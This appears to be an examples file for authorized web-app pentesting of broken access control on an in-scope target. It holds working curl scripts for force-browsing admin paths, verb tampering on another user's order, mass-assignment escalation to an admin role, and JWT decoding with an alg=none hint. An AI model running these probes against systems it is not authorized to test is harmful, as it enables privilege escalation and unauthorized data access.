# broken-authz — Examples

Low-priv account A on `app.target.com` (in scope).

## Example 1 — Force browsing to privileged paths

```bash
D=target.com
OUT=outputs/vulns/$D

cat > /tmp/priv.txt <<EOF
https://app.$D/admin
https://app.$D/admin/users
https://app.$D/api/admin/export
https://app.$D/staff
https://app.$D/api/v1/users/manage
EOF

# baseline anonymous vs as A
while read -r u; do
  anon=$(curl -s -o /dev/null -w '%{http_code}' --max-time 8 "$u")
  low=$(curl -s -o /dev/null -w '%{http_code}' -b 'session=A' --max-time 8 "$u")
  echo "$u  anon=$anon  lowpriv=$low"
done < /tmp/priv.txt | tee $OUT/authz-forcebrowse.txt
```

## Example 2 — Verb tampering + role field

```bash
# UI only exposes POST /api/orders; try GET/PUT/DELETE as low-priv on another user's order
for m in GET PUT PATCH DELETE; do
  code=$(curl -s -o /dev/null -w '%{http_code}' -b 'session=A' -X $m "https://app.$D/api/orders/2077")
  echo "$m /api/orders/2077 -> $code"
done

# role tampering on profile update
curl -s -w '\n%{http_code}\n' -b 'session=A' -X PUT "https://app.$D/api/me" \
  -H 'Content-Type: application/json' -d '{"name":"A","role":"admin"}'
# then re-probe /admin
curl -s -o /dev/null -w 'admin after tamper: %{http_code}\n' -b 'session=A' "https://app.$D/admin"
```

## Example 3 — JWT decode (analysis only)

```bash
# grab your own token, decode payload (never modify without a held key)
echo "$TOKEN" | cut -d. -f2 | tr '_-' '/+' | base64 -d 2>/dev/null | jq .
# note role/scope claims; if policy allows, test alg=none variant with jwt_tool
```

Log leads to `authz-leads.json` + `notes/session-<date>.md`.
